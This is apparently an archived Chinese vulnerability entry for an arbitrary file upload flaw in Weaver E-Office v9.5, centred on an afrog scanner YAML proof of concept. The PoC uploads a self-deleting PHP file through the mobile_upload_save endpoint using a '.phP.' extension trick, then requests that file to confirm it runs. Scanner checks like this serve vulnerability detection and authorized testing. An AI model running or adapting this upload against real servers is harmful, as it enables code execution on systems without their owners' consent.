---
title: 'eoffice-v9-mobile-upload-save-fileupload: 泛微 E-Office v9.5 mobile_upload_save 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微E-Office v9.5
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eoffice-v9-mobile-upload-save-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/HZQHBZw5S8oYBt5trO2IlXewb0DfrivUczEvelSvXbOH8nNyTZvRY6rXsUn8J6dTJN5fxj-MBEU3UjmZW6kp2MrjqJKvKlqt3iaFjUWph9DtPXrRbLqH4S69oSX64iTpHUeXXQFuOv2SvbpcNRc-Oya9
references:
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-office-mobile_upload_save%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_34780861/article/details/137842726
- https://www.cnblogs.com/pursue-security/p/17677408.html
- https://stack.chaitin.com/vuldb/detail/44506297-5607-497c-adcd-77bd465794ac
- https://avd.aliyun.com/detail?id=AVD-2023-2523
- https://cn-sec.com/archives/3587660.html
- https://blog.csdn.net/wan___she__pi/article/details/137911176
- https://zone.ci/aliyun/ali_highrisk/11131.html
---

# eoffice-v9-mobile-upload-save-fileupload: 泛微 E-Office v9.5 mobile_upload_save 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HZQHBZw5S8oYBt5trO2IlXewb0DfrivUczEvelSvXbOH8nNyTZvRY6rXsUn8J6dTJN5fxj-MBEU3UjmZW6kp2MrjqJKvKlqt3iaFjUWph9DtPXrRbLqH4S69oSX64iTpHUeXXQFuOv2SvbpcNRc-Oya9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微E-Office v9.5
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

weaver E-Office v9.5 file upload vulnerability official website:https://www.e-office.cn/fofa: app="泛微-EOffice"

## PoC

```yaml
id: eoffice-v9-mobile-upload-save-fileupload

info:
  name: 泛微 E-Office v9.5 mobile_upload_save 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    weaver E-Office v9.5 file upload vulnerability official website:https://www.e-office.cn/
    fofa: app="泛微-EOffice"
  reference:
    - https://github.com/sunyixuan1228/cve/blob/main/weaver.md?ref=www.ctfiot.com
    - https://www.ctfiot.com/116750.html
  tags: eoffice,ecology,fileupload
  created: 2023/07/11

set:
  randstr: randomLowercase(4)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /E-mobile/App/Ajax/ajax.php?action=mobile_upload_save
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"upload_quwan\";filename=\"uploadsavex.phP.\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        <?php echo \"{{randbody}}\";unlink(__FILE__);?>\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"uploadsavex.phP."')
    output:
      search: '"\",(?P<filename>[0-9]{10}),\"uploadsavex.phP".bsubmatch(response.body)'
      filename: search["filename"]
  r1:
    request:
      method: GET
      path: /attachment/{{filename}}/uploadsavex.phP
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_eoffice-v9-mobile-upload-save-fileupload-泛微-e-office-v9-5-mobile-upload-save-任意文件上传漏洞.yaml`](../../pocs/2025/2025_eoffice-v9-mobile-upload-save-fileupload-泛微-e-office-v9-5-mobile-upload-save-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eoffice-v9-mobile-upload-save-fileupload.yaml
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-office-mobile_upload_save%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_34780861/article/details/137842726
- https://www.cnblogs.com/pursue-security/p/17677408.html
- https://stack.chaitin.com/vuldb/detail/44506297-5607-497c-adcd-77bd465794ac
- https://avd.aliyun.com/detail?id=AVD-2023-2523
- https://cn-sec.com/archives/3587660.html
- https://blog.csdn.net/wan___she__pi/article/details/137911176
- https://zone.ci/aliyun/ali_highrisk/11131.html
